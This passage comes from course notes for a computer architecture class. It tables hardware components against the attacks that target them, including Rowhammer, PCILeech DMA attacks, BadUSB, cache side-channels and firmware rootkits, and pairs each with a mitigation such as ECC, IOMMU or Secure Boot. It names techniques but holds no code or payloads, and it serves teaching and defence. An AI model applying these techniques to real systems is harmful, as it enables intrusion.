| DRAM rows                     | Rowhammer bit flips                  | ECC RAM, refresh rate increase         |
| Bus / DMA                     | PCILeech, Evil Maid attacks          | IOMMU (VT-d), Thunderbolt auth         |
| I/O subsystem                 | BadUSB, HID injection, keyloggers    | USBGuard, endpoint protection          |
| ALU integer math              | Integer overflow → heap overflow     | SafeInt, compiler sanitizers           |
| Cache (between CPU and RAM)   | Cache side-channel (Flush+Reload)    | Constant-time code, cache partitioning |
| BIOS/UEFI firmware            | Firmware rootkit                     | Secure Boot, UEFI signing, TPM         |

---

_Notes compiled for Computer Architecture course — Cybersecurity Department_
_Lab environment: Kali Linux (attacker) | Metasploitable2 (victim) | Personal web servers_
_For educational and authorized testing purposes only._
